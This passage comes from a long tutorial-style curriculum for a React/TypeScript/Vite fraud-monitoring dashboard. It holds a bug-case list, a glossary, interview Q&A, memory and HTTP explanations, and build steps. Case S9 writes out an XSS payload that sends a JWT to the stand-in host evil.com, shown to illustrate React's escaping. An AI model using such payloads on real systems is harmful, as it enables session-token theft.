4. **Case S4 (`Accidental Duplicate WebSocket Connections on Day 59`):** *Opening tab triggers 2 live connections to Go Gateway `/ws`!*  
   -> **Diagnosis:** `<StrictMode>` exposed a missing `return () => ws.close()` cleanup inside `useEffect`. Adding cleanup fixes both StrictMode AND fast tab navigation leaks!
5. **Case S5 (`Analyst Clicks Wrong Transaction During High-Velocity Burst`):** *Expanded SHAP drawer jumps to another row when a new transaction prepends at top!*  
   -> **Diagnosis:** Developer used `key={index}` instead of immutable `key={tx.transactionId}` inside `.map()`.
6. **Case S6 (`Floating-Point Money Formatting Bug`):** *`$19.99 + $0.01` renders `$19.999999999999996` in UI!*  
   -> **Diagnosis:** Never do IEEE-754 float arithmetic in JavaScript for balances! Keep integer `amountCents` everywhere (matching NOVARIS Go PostgreSQL `amount_cents`) and divide by `100` strictly at final `.toFixed(2)` formatting!
7. **Case S7 (`Type Alias Leaks Circular Dependency?`):** *Importing `ShellEnvironmentConfig` between two modules causes `undefined` export?*  
   -> **Diagnosis:** With `"verbatimModuleSyntax": true`, `import type` emits **zero runtime `import` statements**, making pure type dependencies 100% cycle-free!
8. **Case S8 (`CSS Design Token Drift Tomorrow on Day 58`):** *Installing TailwindCSS overwrites reset padding or border-box?*  
   -> **Diagnosis:** All custom colors/fonts/shadows live cleanly under `--nv-*` namespaced properties in `tokens.css` rather than generic `.container` / `.card` class collisions.
9. **Case S9 (`XSS via Crafted Merchant Name`):** *Fraudster creates merchant named `<script>fetch('evil.com?jwt='+...)</script>`.*  
   -> **Diagnosis:** React JSX escapes `{tx.merchantName}` text nodes automatically, rendering harmless literal angle brackets without script execution.
10. **Case S10 (`Browser Tab Crashes After 40 Minutes of Live Stream`):** *Heap spikes past `2 GB` in Operations Center kiosk!*  
    -> **Diagnosis:** Unbounded event arrays without ring-buffer truncation (`events.slice(0, 200)`).
11. **Case S11 (`Stale Score Cache Displayed After Analyst Adjudication`):** *Analyst clicks `Confirm Fraud`, refreshes tab, old `REVIEW` status returns briefly!*  
    -> **Diagnosis:** Forgot `queryClient.invalidateQueries()` after `POST` mutation + stale HTTP cache header; solved cleanly on Day 64 via TanStack Query mutations.
12. **Case S12 (`Mock Data Hiding Broken Backend Route`):** *Demo works visually on Day 57 laptop, fails against Docker Compose Go Gateway on Day 64!*  
    -> **Diagnosis:** Day 57 explicitly banned fake mock payment records—keeping slot telemetry transparent until Day 59/64 wires real endpoints cleanly!

---

## 48. Extended Phase 5 Beginner-to-Principal Glossary (`Terms 29–60`)

| # | Term | Clear First-Principles Definition | Phase 5 Day |
| :---: | :--- | :--- | :---: |
| **29** | **Fiber Double Buffering** | Maintaining `current` and `workInProgress` Fiber trees linked by `.alternate` for tear-free atomic DOM commits. | Day 57 |
| **30** | **Concurrent Lanes** | 31-bit priority bitmask letting urgent user clicks preempt non-urgent background list transitions. | Day 57 |
| **31** | **Automatic Batching** | Merging multiple `setState` calls inside async callbacks/WebSockets into 1 single React render pass. | Day 57 |
| **32** | **Algebraic Sum Type** | Union type (`A \| B`) restricting values to exact known discrete cases (`|A| + |B|`). | Day 57 |
| **33** | **Product Type** | Record/object `interface` combining fields simultaneously (`|A| * |B|`). | Day 57 |
| **34** | **Control-Flow Narrowing** | Compiler tracing `if / throw / return` guards to shrink broad unions (`HTMLElement \| null` -> `HTMLElement`). | Day 57 |
| **35** | **Rolldown / Native Pre-Bundling** | Compiled high-speed bundler condensing noisy `node_modules` exports once into `.vite/deps/` cache. | Day 57 |
| **36** | **Content Hashing** | Embedding file digest in chunk filename (`react-vendor-BiUY56GW.js`) enabling infinite immutable CDN caching. | Day 57 |
| **37** | **Dead-Code Elimination (`DCE`)** | Removing unreachable exports statically during `vite build` to minimize JS bundle transfer. | Day 57 |
| **38** | **Origin Tuple** | `(scheme, host, port)` triplet checked by browsers (`http://127.0.0.1:5173` vs `:8080`) under Same-Origin Policy. | Day 57 |
| **39** | **Utility-First CSS** | Composing atomic layout/color utility classes (`gap-4`, `p-3`) instead of deep nested `.css` overrides. | Day 58 |
| **40** | **Radix Primitives** | Unstyled accessible UI primitives handling focus traps, ARIA states & keyboard nav underneath Shadcn UI. | Day 58 |
| **41** | **HTTP `101 Switching Protocols`** | Upgrade response transforming a normal TCP HTTP handshake into a permanent full-duplex WebSocket stream. | Day 59 |
| **42** | **Backpressure / Ring Buffer** | Fixed-capacity FIFO buffer bounding browser DOM/RAM growth under high-TPS WebSocket firehoses. | Days 59–60 |
| **43** | **HTML5 `<canvas>` Rasterizer** | Pixel-buffer drawing API avoiding thousands of heavy SVG DOM nodes in high-FPS Apache ECharts telemetry. | Day 60 |
| **44** | **SHAP Attribution Waterfall** | Ranked horizontal divergence plot decomposing log-odds $z(x) = \phi_0 + \sum \phi_j$ per flagged case. | Day 61 |
| **45** | **Reject Option (`Chow 1970`)** | Optimal `[30, 70)` uncertainty zone routing ambiguous predictions to human analysts instead of bad auto-decisions. | Days 54 & 61 |
| **46** | **Client vs Server State** | Separating browser-owned local UI toggles (`useState`) from cached shared backend snapshots (`TanStack Query`). | Days 57 & 64 |
| **47** | **Stale-While-Revalidate** | Serving instant cached server data visually while silently fetching fresh backend confirmation in the background. | Day 64 |
| **48** | **Optimistic UI Mutation** | Updating triage status immediately upon analyst click, automatically rolling back cleanly if backend returns `4xx/5xx`. | Day 64 |
| **49** | **Airflow `DAG` Acyclicity** | Directed graph without feedback loops guaranteeing every scheduled ETL/ML pipeline terminates in finite topological order. | Days 65–66 |
| **50** | **Idempotent Task Retries** | Ensuring re-running a failed Airflow extraction task for `execution_date` produces identical outputs without duplicate training rows. | Day 66 |
| **51** | **MLflow Experiment Lineage** | Cryptographic binding linking training hyperparams, PR-AUC metrics, Feast `schema_sha256`, & compiled `.onnx` artifacts. | Day 67 |
| **52** | **Champion-Challenger Gate** | Automated multi-metric check (`PR-AUC`, `ONNX parity <= 1e-5`, `< 12ms P99`) before promoting `Staging -> Production`. | Days 67 & 69 |
| **53** | **Covariate Drift ($P(X)$)** | Shift in live transaction feature distributions (`amount`, `velocity_1h`) away from historical training distributions. | Day 68 |
| **54** | **Concept Drift ($P(Y \mid X)$)** | Shift in fraud label patterns meaning identical old features now imply different fraud probability! | Day 68 |
| **55** | **Population Stability Index (`PSI`)** | Symmetric quantile histogram divergence flagging mild (`0.10–0.25`) or severe (`>= 0.25`) input drift. | Day 68 |
| **56** | **Kolmogorov-Smirnov (`KS`)** | Non-parametric max vertical gap between two empirical CDF curves (`p < 0.05` rejects identical distributions). | Day 68 |
| **57** | **Label Delay Window** | `30–90` day chargeback lag cured by Day 61 human triage emitting same-day ground truth into `fraud_reviews`. | Days 61 & 66 |
| **58** | **PCI-DSS Scope Isolation** | Keeping raw cardholder PANs/CVVs strictly out of React state, browser storage, logs, & URL query strings. | Days 57–64 |
| **59** | **Maker-Checker Control** | Dual-operator audit governance over sensitive banking threshold adjustments & model overrides. | Days 61–70 |
| **60** | **Zero-Downtime Hot-Swap** | Atomic swap loading promoted MLflow `.onnx` weights into `services/fraud-ml` without dropping active HTTP checkouts. | Day 69 |

---

## 49. Extended Principal Engineering Interview Q&A Bank (`Questions 21–35`)

21. **Q: Explain mathematically why React reconciles trees in $\mathcal{O}(n)$ rather than Zhang-Shasha's $\mathcal{O}(n^3)$?**  
    *A:* React assumes disjoint component types have disjoint subtrees (skipping cross-type matching) and relies on developer-supplied immutable `key`s across dynamic sibling arrays to match nodes via $\mathcal{O}(1)$ map lookups.
22. **Q: What happens inside React Fiber when you click `Trigger Triage State (54)` inside `VirtualDomProbe.tsx`?**  
    *A:* `setProbe(prev => ...)` schedules a `SyncLane` update on `VirtualDomProbe`'s Fiber; React double-buffers a Work-In-Progress tree skipping `<ShellHeader>`/`<footer>`, computes minimal diff flags (`5` changed text leaf nodes), commits atomically, and swaps `root.current`.
23. **Q: Why must React list `key`s NEVER be array indices in a live streaming fraud alert feed?**  
    *A:* Prepending 1 new alert shifts every index $i \to i+1$, breaking React's row identity mapping, scrambling expanded SHAP accordions/checkboxes onto wrong `transaction_id`s, and forcing `N` wasteful row updates instead of `1` insertion.
24. **Q: Contrast `unknown` (`Top Type` $\top$) vs `any` in TypeScript 7 for incoming JSON WebSocket frames.**  
    *A:* `unknown` forces runtime schema narrowing/validation (`Day 59` JSON shape check) before property access; `any` bypasses type soundness completely, letting typos (`evt.txAmount`) explode at runtime.
25. **Q: What is Vite's cold-start asymptotic advantage over Webpack as a dashboard scales to `2,000+` modules?**  
    *A:* Webpack pays $\Theta(M)$ total module graph compilation upfront on startup; Vite pre-bundles third-party `node_modules` once via Rolldown and compiles strictly the $\mathcal{O}(R)$ reachable route modules lazily over native ESM HTTP (`313ms` startup).
26. **Q: Why did TypeScript `7.1.2` emit `TS5102` when we had `"baseUrl": "."` alongside `"paths"`?**  
    *A:* TypeScript 7 removed `baseUrl` completely to eliminate ambiguous non-relative import resolution; resolving `@/*` directly relative to `tsconfig.app.json` via `"paths"` works cleanly with `0` errors.
27. **Q: Calculate exact HTTP cache savings across 20 sprints using our measured `dist/` chunk sizes.**  
    *A:* With `react-vendor` (`67.92 kB` gzip) isolated from app code (`4.58 kB` gzip), `93.68%` of JS bytes stay hash-pinned across UI deploys (`159.5 kB` cumulative vs `1,450 kB` single-bundle over 20 updates).
28. **Q: Why does a real-time FinTech dashboard prefer `Apache ECharts` HTML5 `<canvas>` over SVG charts at `1,000+` live points?**  
    *A:* Manipulating thousands of SVG `<path>`/`<rect>` DOM nodes per second chokes layout/recalc, whereas `<canvas>` paints directly into a GPU-composited bitmap buffer cleanly at `60 FPS`.
29. **Q: Why is a full-duplex WebSocket strictly superior to `500ms` HTTP polling for transaction monitoring?**  
    *A:* Polling wastes Gateway CPU/goroutines on empty responses and caps freshness at `poll_interval`; one `HTTP 101` WebSocket frame pushes events instantaneously (`2–14 byte` overhead) only when transactions actually score!
30. **Q: Distinguish React client UI state (`useState`) from server cache state (`TanStack Query`)?**  
    *A:* UI state (`activeView`, `density`, filter toggles) originates & lives purely in the browser; server state (`fraud_reviews` queue, settled metrics) is shared, asynchronous, cached remote truth requiring staleness, retries & mutation invalidation.
31. **Q: Why can fraud AI models lose 40% recall in production even when code, weights, and servers stay 100% unchanged?**  
    *A:* **Covariate drift** ($P(X)$ shifts during shopping spikes) and **Concept drift** ($P(Y \mid X)$ shifts as fraudsters switch tactics)—detected continuously on Day 68 via **Evidently AI** (`PSI >= 0.25`, `KS p < 0.05`).
32. **Q: How does Week 9's Analyst Triage UI directly rescue Week 10's Airflow Retraining DAG?**  
    *A:* Chargebacks arrive `30–90` days late; human verdicts inside Day 61's React SHAP Workbench persist verified labels into `fraud_reviews` the exact same day, feeding fresh signal into Day 66's nightly Airflow DAG!
33. **Q: Why does `VirtualDomProbe.tsx` compute `bandForScore()` on the fly instead of storing `band` inside `useState`?**  
    *A:* Keeping two synchronized states (`score` + `band`) invites stale transition bugs; deriving `band` purely during render guarantees 100% consistency (`0-30 / 30-70 / 70-100`).
34. **Q: Why does `<StrictMode>` help catch Day 59 WebSocket bugs *before* production?**  
    *A:* Dev double-invocation checks immediately expose missing `ws.close()` cleanup handlers locally instead of leaking duplicate open sockets on analyst tabs.
35. **Q: How do `verify_day57_react.{ps1,sh}` prove both offline DOM correctness AND live ESM runtime execution?**  
    *A:* Stages 1–3 prove `tsc -b --noEmit` (`0` errors), `Vitest 5/5` JSDOM specs (`176ms`), and Rolldown bundle emission (`195ms`); Stage 4 boots an actual Vite server on `127.0.0.1:15173` and probes live compiled JS over HTTP `200 OK`!

---

## 50. Master Phase 5 Architectural Progression Diagram & Final Day 57 Graduation Seal

```mermaid
flowchart LR
    D57["DAY 57 (TODAY ✅)\nReact 19.3.1 + TS 7.1.2 + Vite 8.4.5\nBlank Shell + VDOM Probe + 5/5 Vitest\nLive 127.0.0.1:15173 HTTP 200"]
    D58["DAY 58 (NEXT)\nTailwindCSS + Shadcn UI\nMaps onto --nv-* Tokens"]
    D5961["DAYS 59–61\nWebSocket Push + ECharts\n+ TreeSHAP Triage UI"]
    D6364["DAYS 63–64\nCheckout Simulator +\nTanStack Query (0 Mocks)"]
    D6570["DAYS 65–70 (Week 10)\nAirflow DAGs + MLflow Registry\n+ Evidently Drift Loop"]

    D57 ==> D58 ==> D5961 ==> D6364 ==> D6570
```

```text
================================================================================
   NOVARIS — 84-DAY MASTER CURRICULUM : DAY 57 COMPLETE KNOWLEDGE SEAL
================================================================================
   Milestone          : Phase 5 Launch — Week 9, Day 57 (`React Project Setup`)
   Stack Certified    : React 19.3.1 | TypeScript 7.1.2 | Vite 8.4.5 | Vitest 5.1.2
   Compiler Check     : tsc -b --noEmit -> 0 errors (TS5102 baseUrl clean!)
   Vitest + JSDOM     : 5 / 5 PASSED (176ms execution, <header> DOM ref invariant)
   Vite Build & Dev   : 195ms dist/ build | 396ms dev ready | GET /../main.tsx -> 200
   Beginner Readiness : Full Phase 5 Stack Encyclopedia (React..Evidently AI) Complete
   Outcome Certified  : Dev server running, blank shell live.
   Next Step          : Day 58 — UI Foundation (`TailwindCSS + Shadcn UI`)
================================================================================
```

---

## 51. Browser Memory Physics: V8 Generational Garbage Collection, Reference Cycles & Closure Leak Prevention

Inside Chrome, Edge, and Node.js (`Vitest`), JavaScript runs on Google's **V8 Engine**. If you ever wondered *why* calling `VirtualDomProbe` repeatedly does not crash the browser—whereas keeping stale WebSocket listeners or unbounded arrays DOES crash enterprise dashboards—you need V8's **Generational Hypothesis**!

### 51.1 Weak Generational Hypothesis & Scavenger vs Mark-Sweep-Compact

Empirical studies across web apps confirm: **over `85–95%` of allocated JS objects die young** (inside a single frame/event). For example, every render of `<VirtualDomProbe />` allocates ~25 short-lived JSX blueprint objects (`_jsx("span", ...)`), diffs them against the previous Fiber tree, and immediately drops them cleanly!

V8 exploits this mathematically by splitting heap RAM into **two distinct zones**:

| V8 Heap Region | Typical Size | Collector Algorithm | Object Types Passing Through in NOVARIS |
| :--- | :---: | :--- | :--- |
| **New Space (Nursery)** | `1–16 MB` (`Semi-Spaces`: `From` & `To`) | **Cheney Scavenger** (Copying Collector, `~0.5–1.5 ms` pause!) | Ephemeral `_jsx(...)` virtual nodes, strings like `'#2'`, Date `.toISOString()`, temporary click closures. Survives 2 flips -> promoted to Old Space! |
| **Old Space (Tenured)** | Hundreds of `MB` | **Major Mark-Sweep-Compact** (`Tri-color Incremental + Concurrent Marking`) | Long-lived `PHASE5_CAPABILITY_SLOTS`, React `FiberRootNode`, `dist/` compiled JS functions, and Day 59+ bounded ring buffers (`200` alerts). |

### 51.2 Three Silent Memory Leaks Beginners Introduce in Real-Time Dashboards

1. **Detached DOM Reference Leaks:**  
   Storing a raw `HTMLElement` reference inside a global array or forgotten `window.addEventListener` closure prevents React from freeing `<main>` subtrees when tabs switch (`Blank Shell -> Virtual DOM Probe`). Rely cleanly on React refs (`useRef` nulled automatically on unmount) and component local `useState`!
2. **Forgotten `WebSocket` / `setInterval` Listeners (`Day 59` Hazard):**  
   Opening `ws.addEventListener('message', handler)` inside `useEffect` without `return () => ws.close()` pins `handler`'s entire lexical scope (all captured state/components!) in Old Space forever—one leaked tab per route switch! Wait until Day 59: Day 57's `<StrictMode>` intentionally mounts -> unmounts -> remounts every component locally specifically to expose missing cleanups immediately!
3. **Unbounded Streaming Arrays (`Day 60` Firehose Hazard):**  
   At `100` live events/sec, an unbounded `events.push(msg)` array grows linearly (`360,000` objects/hr -> `Old Space` promotion storm -> major Mark-Compact pauses stutter UI!). Bounding every streaming state slice with `.slice(0, MAX_BUFFER)` caps heap allocation cleanly at **constant $\mathcal{O}(1)$ steady state**!

---

## 52. HTTP/1.1 vs HTTP/2 Multiplexing vs WebSocket Wire Dissection & Vite Proxy TCP Packet Trace

### 52.1 Why Native ESM (`Vite`) Feels Instant Over Localhost (`HTTP/1.1` Keep-Alive & `HTTP/2`)

When Chrome requests `22` small ES modules during dev (`main.tsx`, `App.tsx`, `ShellHeader.tsx`, ...), why doesn't setting up `22` TCP connections (`SYN -> SYN-ACK -> ACK`) stall cold start?
- **HTTP/1.1 Persistent Connections (`Keep-Alive`):** Modern browsers hold `6` parallel Keep-Alive TCP sockets per `(host, port)` origin, pipelining multiple `.tsx` fetches across reused warm sockets (`0` repeated TCP handshakes!).
- **Behind Production TLS (`HTTP/2` Multiplexing in Phase 6 Nginx/CDN):** Over a single TLS TCP connection, HTTP/2 multiplexes binary `HEADERS` + `DATA` frames interleaved concurrently with **HPACK header compression**—pulling `react-vendor-BiUY56GW.js` (`67.92 kB` gzip) and `index-DsfWu_4G.js` (`4.58 kB` gzip) in parallel without head-of-line socket limits!

### 52.2 Dissecting an Exact Day 57 Dev HTTP Exchange (`Browser -> Vite :5173`) vs Backend Proxy (`Vite -> Go :8080`)

```text
── Case A: Browser loads React entry (`GET /src/main.tsx`) ──────────────────────────
GET /src/main.tsx HTTP/1.1
Host: 127.0.0.1:5173
Accept: */*

HTTP/1.1 200 OK
Content-Type: text/javascript
Cache-Control: no-cache
ETag: W/"48a-..."

import { jsxDEV as _jsxDEV } from "/node_modules/.vite/deps/react_jsx-dev-runtime.js";
import { StrictMode } from "/node_modules/.vite/deps/react.js";
import { createRoot } from "/node_modules/.vite/deps/react-dom_client.js";
import { App } from "/src/App.tsx";
...
```

```text
── Case B: Future React API query (`GET /api/gateway/healthz`) via Vite Proxy ────────
1. Browser sends SAME-ORIGIN HTTP request (zero CORS preflight!):
   GET http://127.0.0.1:5173/api/gateway/healthz

2. Vite `server.proxy['/api/gateway']` matches prefix, rewrites `^/api/gateway -> ""`,
   sets `changeOrigin: true`, and forwards directly over loopback TCP:
   GET http://127.0.0.1:8080/healthz

3. Go Gateway answers `{"status":"ok"}` -> Vite pipes response seamlessly back to :5173!
```

Notice how **no browser CORS header weakens security**, and moving into **Phase 6 Kubernetes Ingress** preserves the exact `/api/gateway`, `/api/fraud`, and `/ws` relative URLs without touching TypeScript application files!

---

## 53. Exact Polyglot Wire Symbiosis: Python Pydantic v2 `schemas.py` Mapped Line-for-Line Into TypeScript 7 Interfaces

One of the highest-impact engineering lessons bridging **Phase 4 (`services/fraud-ml`)** and **Phase 5 (`frontend/`)** is seeing how **Rust-validated Python Pydantic v2 JSON schemas** (`services/fraud-ml/app/schemas.py`) align character-for-character with **compile-time TypeScript 7 `readonly` interfaces**:

### 53.1 Readiness Telemetry (`GET /api/fraud/ready` -> `ReadyResponse`)

| Python Field (`app/schemas.py`) | Python Type | TypeScript 7 Field Mapping | Dashboard UI Usage (`Weeks 9–10`) |
| :--- | :--- | :--- | :--- |
| `ready` | `bool` | `readonly ready: boolean` | Top header green/amber Fraud AI health indicator |
| `service` | `str` | `readonly service: string` | Service discovery chip (`"novaris-fraud-ml"`) |
| `model_mode` | `str` | `readonly model_mode: string` | Confirms `"onnx-runtime"` active (`not mock`) |
| `sla_budget_ms` | `float` | `readonly sla_budget_ms: number` | Renders dashed `12.0 ms` SLA line on Day 60 ECharts |
| `onnx_loaded` | `bool` | `readonly onnx_loaded: boolean` | Confirms warm `.onnx` C++ InferenceSession |
| `onnx_sha256_prefix` | `Optional[str]` | `readonly onnx_sha256_prefix: string \| null` | Displays deployed model digest alongside Day 67 MLflow version |
| `schema_sha256_prefix` | `Optional[str]` | `readonly schema_sha256_prefix: string \| null` | Verifies Feast `37D` contract parity (`e4daf486...`) |
| `shap_loaded` | `bool` | `readonly shap_loaded: boolean` | Signals synchronous Lundberg TreeSHAP readiness |
| `feast_loaded` | `bool` | `readonly feast_loaded: boolean` | Signals Feast SQLite/Redis online store readiness |

### 53.2 Live Scoring Verdict & Explainability (`POST /v1/score` -> `FraudScoreResponse` & `ShapFeatureFactor`)

Look how cleanly our verified Phase 4 scoring output translates into upcoming TypeScript interfaces (`Days 59–64`):

```typescript
/** Mirrors Python `FraudDecision` enum & calibrated Day 54 3-band policy (`0-30/30-70/70-100`). */
export type FraudDecision = 'CLEARED' | 'REVIEW' | 'DECLINED';

/** Mirrors `ShapFeatureFactor` in `services/fraud-ml/app/schemas.py`. */
export interface ShapFeatureFactor {
  readonly feature: string;
  readonly human_label: string;
  readonly feature_value: number;
  readonly shap_log_odds: number;
  readonly probability_delta_pct: number;
  readonly abs_importance_share_pct: number;
  readonly direction: 'risk_increasing' | 'risk_decreasing' | 'neutral';
}

/** Mirrors `FraudScoreResponse` returned synchronously (`< 12ms`) by ONNX + TreeSHAP. */
export interface FraudScoreResponse {
  readonly transaction_id: string;
  readonly risk_score: number;
  readonly decision: FraudDecision;
  readonly fallback_used: boolean;
  readonly source: string;
  readonly model_version: string;
  readonly inference_ms: number;
  readonly shap_base_value: number;
  readonly shap_baseline_risk_pct: number;
  readonly shap_total_log_odds: number;
  readonly top_factors?: readonly ShapFeatureFactor[];
}
```

**Why FinTech Polyglot Symbiosis Eliminates Bugs:**
- Notice integer money (`amount_cents: number` validated strictly positive in Pydantic `gt=0` and Go `int64`) NEVER uses decimal dollar floats in JSON!
- Notice `'CLEARED' | 'REVIEW' | 'DECLINED'` matches Day 57's `VirtualDomProbe.tsx` `bandForScore()` union **character-for-character**!

---

## 54. Side-by-Side Comparison: Imperative Vanilla JS vs React 19 Declarative TypeScript Across Real FinTech Tasks

To make *why* Phase 5 chose React 19 + TypeScript 7 crystal clear to absolute beginners, compare **two identical interactive features** implemented the old manual DOM way versus NOVARIS's clean React 19 + TypeScript way:

### Task A — Switching Triage Views & Updating Risk Band Without Header Flicker

#### Approach 1: Imperative Vanilla JavaScript (Error-Prone Manual Mutation)
```javascript
// Imperative JS: Must track EVERY CSS class, DOM ID, and attribute cleanup manually!
let cycle = 1;
document.getElementById('btn-triage').addEventListener('click', () => {
  cycle += 1;
  const score = 54;
  document.getElementById('cycle-val').textContent = '#' + cycle;
  document.getElementById('score-val').textContent = score + ' / 100';
  const bandEl = document.getElementById('band-val');
  bandEl.textContent = score >= 70 ? 'DECLINED' : score >= 30 ? 'REVIEW' : 'CLEARED';
  // Bug waiting to happen: if another developer adds a 4th panel or renames #cycle-val,
  // zero compile errors happen—runtime crashes silently with `Cannot set properties of null`!
});
```

#### Approach 2: Declarative React 19 + TypeScript 7 (`frontend/src/components/VirtualDomProbe.tsx`)
```tsx
// Single source of truth (`probe` state) + derived pure band function + compile-time check:
const activeBand = bandForScore(probe.simulatedRiskScore); // Impossible to drift!

<span className="nv-probe-val" data-testid="probe-band-value">
  {activeBand}
</span>
```
If ANY prop name, union literal (`'REVIEW'`), or attribute misspelling happens anywhere, **`tsc -b --noEmit` blocks the build before Vite serves a single byte**!

### Task B — Rendering Dynamic Lists (`Capability Slots` Today -> `Flagged Transactions` Day 61)

| Dimension | Vanilla `innerHTML += ...` Loop | NOVARIS React 19 `.map(...)` With `key` |
| :--- | :--- | :--- |
| **XSS Protection** | Raw string concatenation executes `<script>` / `<img onerror=...>` unless manually escaped every time | Automatically escapes `{slot.summary}` / `{tx.merchant}` text nodes cleanly |
| **DOM Re-Creation** | Destroys & rebuilds ALL rows (`O(N)` full layout reflow), wiping focus & open drawers | Reconciles linearly by `key={slot.id}`, preserving untouched sibling nodes |
| **Accessibility** | Easy to drop `aria-selected` / `tabIndex` sync | Declarative `aria-selected={activeView === tab.id}` stays synced on every render |

---

## 55. Step-by-Step Build-From-Scratch Manual (`Empty Folder -> Live Verified React 19 + TS 7 + Vite 8 Shell`)

Want to understand **exact chronological steps** an engineer follows to recreate Day 57 cleanly from an empty `frontend/` directory? Follow these `12` ordered steps:

1. **Verify Host Toolchain:** Confirm Node.js `>= 22` (`v24.14.0` installed) & npm `>= 10` (`11.9.0` installed).
2. **Declare `frontend/package.json`:** Pin `react@^19.3.1`, `react-dom@^19.3.1`, `vite@^8.4.5`, `@vitejs/plugin-react@^6.4.0`, `typescript@^7.1.2`, `vitest@^5.1.2`, `jsdom@^31.3.0`, `@testing-library/*`, and `"type": "module"`.
3. **Install & Audit Lockfile (`npm install`):** Resolves `99` deterministic packages into `node_modules/` + `package-lock.json` with `0` vulnerabilities.
4. **Configure Composite Strict TypeScript (`tsconfig.json`, `tsconfig.app.json`, `tsconfig.node.json`):** Isolate DOM browser globals (`app`) from Node config types (`node`), enable `strict: true`, `noUncheckedIndexedAccess`, `verbatimModuleSyntax`, `erasableSyntaxOnly`, and `@/*` path aliases (*without* deprecated TS7 `baseUrl`).
5. **Configure Vite 8 + Reverse Proxies + Vitest (`vite.config.ts`):** Register `@vitejs/plugin-react`, `@` path alias, `server.proxy` (`/api/gateway -> :8080`, `/api/fraud -> :8090`, `/ws -> ws://:8080`), `manualChunks` (`react-vendor`), and JSDOM test harness.
6. **Create Single-Root `index.html` & Ambient `src/vite-env.d.ts`:** Define `<div id="root"></div>`, inline SVG icon (`0` missing requests), and typed `VITE_*` variables.
7. **Define Immutable Domain Types & Config (`src/types/shell.ts`, `src/config/environment.ts`):** Freeze `ShellViewMode`, `ShellDensity`, `ShellEnvironmentConfig`, and zero-mock `PHASE5_CAPABILITY_SLOTS`.
8. **Author FinTech Semantic CSS Tokens & Layout (`src/styles/tokens.css`, `src/styles/shell.css`):** Establish obsidian dark theme variables (`--nv-*`), WCAG `prefers-reduced-motion` guards, sticky glass header, and responsive grids.
9. **Build Modular React 19 Shell Components (`src/components/*.tsx`):** Implement `ShellHeader`, `BlankWorkspaceCanvas`, `VirtualDomProbe`, & `ArchitectureBlueprintPane`.
10. **Mount Root With `createRoot` & `<StrictMode>` (`src/App.tsx`, `src/main.tsx`):** Compose declarative views cleanly behind `StrictMode` purity verification.
11. **Write Automated JSDOM + Reference-Identity Tests (`tests/setup.ts`, `tests/App.test.tsx`):** Prove all `5` accessibility, Virtual DOM diffing (`toBe(headerBefore)`), density, & config invariants.
12. **Automate Cross-Platform 4-Stage CI Verification (`scripts/frontend/verify_day57_react.{ps1,sh}`):** Chain `npm run typecheck` -> `npm run test` -> `npm run build` -> live HTTP ESM server probe on `:15173` (`DAY_57_REACT_VITE_SHELL_VERIFIED`).

---

## 56. Master Phase 5 Quantitative Mathematics, Big-O Complexity & Formula Quick-Reference Compendium

| Domain | Mathematical Relationship / Bound | Observed NOVARIS Value / Guarantee |
| :--- | :--- | :--- |
| **UI State Mapping** | $T = f(s), \quad f : \mathcal{S} \to \mathcal{T}_{\text{virtual}}$ | Single source of truth replaces $\mathcal{O}(\|\mathcal{S}\|^2)$ imperative mutation edges |
| **Exact vs Fiber Tree Diff** | $\mathcal{O}(n^3)$ Tai / Zhang-Shasha $\longrightarrow$ **$\mathcal{O}(n)$ React Heuristic** | `$640,000\times$` speedup at `n = 800` DOM nodes (`< 0.15ms` on Day 57's `48` nodes) |
| **Keyed List Matching** | Naive scan $\mathcal{O}(m^2)$ $\longrightarrow$ Hash-keyed bijection **$\mathcal{O}(m)$** | Prepending 1 live payment row inserts cleanly without touching siblings |
| **Frame Latency Budget** | $\Delta t_{60} = 16.67\text{ ms}$, $\quad \Delta t_{120} = 8.33\text{ ms}$ | Day 57 Fiber reconciliation uses `< 2%` of a `120 Hz` monitor budget |
| **Vite ESM Cold Start** | Webpack $\Theta(M)$ total modules $\longrightarrow$ Vite **$\mathcal{O}(R)$** active route | **`396 ms`** live dev startup regardless of total repository size |
| **Vendor Chunk Cache Ratio** | $\frac{67.92}{67.92 + 4.58} = \mathbf{93.68\%}$ stable bytes across deploys | **`195 ms`** production build; app code updates transmit `4.58 kB` gzipped! |
| **TypeScript Sum / Product** | $\|A \mid B\| = \|A\| + \|B\|$, $\quad \|A \times B\| = \|A\| \cdot \|B\|$ | `'canvas' \| 'vdom-probe' \| 'blueprint'` ($3$) $\times$ Density ($2$) = `$6$` valid states |
| **3-Band Decision Policy** | $\sigma(z) = (1 + e^{-z})^{-1}$; `<30 CLEARED \| 30-69 REVIEW \| >=70 DECLINED` | Identical logic in Python `fraud-ml` & TypeScript `VirtualDomProbe` |
| **SHAP Efficiency Axiom** | $\phi_0 + \sum_{j=1}^{37} \phi_j(x) = z(x)$ | Explains every flagged `REVIEW` transaction completely in Day 61 UI (`1.51e-14` err) |
| **Streaming Tail Quantile** | $P_q = L_{(\lfloor r \rfloor)} + (r - \lfloor r \rfloor)(L_{(\lceil r \rceil)} - L_{(\lfloor r \rfloor)})$ | Live Day 60 ECharts tracks truthful $P_{99}$ vs misleading mean latency |
| **Evidently Covariate PSI** | $\text{PSI} = \sum_{b=1}^{B} (p_b^{\text{live}} - p_b^{\text{ref}})\ln(p_b^{\text{live}} / p_b^{\text{ref}})$ | Severe drift trigger `PSI >= 0.25` kicks off Day 66/69 automated retraining! |
| **Kolmogorov-Smirnov Drift** | $D_{\text{KS}} = \sup_x \|F_{\text{live}}(x) - F_{\text{ref}}(x)\|$ | Distribution-free test (`p < 0.05`) alerting covariate & prediction shift |

---

## 57. Extended Phase 5 Flashcards (`F6–F25`) Across Frontend Systems, Data Science & Closed-Loop MLOps

| Card | Prompt | Verified Technical Answer |
| :---: | :--- | :--- |
| **F6** | Why does JSX compile to `_jsx(...)` calls with a `Symbol` `$$typeof`? | Prevents raw JSON strings injected via compromised APIs from impersonating forged React DOM elements (defense against XSS forgery). |
| **F7** | Why must Hooks NEVER sit inside `if` branches or loops? | React stores hooks in a positional linked list (`memoizedState`) on the Fiber node; conditional calls shift indices and corrupt state! |
| **F8** | What does `WorkInProgress.alternate` achieve in React Fiber? | Double buffering: computes the next Virtual DOM off-screen before flipping `root.current` atomically during Commit Phase. |
| **F9** | What happens when TypeScript has `"verbatimModuleSyntax": true`? | `import type` statements vanish completely at emit (`0` runtime circular dependency edges and `0` emitted JS bytes). |
| **F10** | Why did we delete `"baseUrl": "."` in `tsconfig.app.json`? | TypeScript `7.1.2` removed `baseUrl` (`error TS5102`); `"paths": { "@/*": ["./src/*"] }` resolves cleanly relative to config location. |
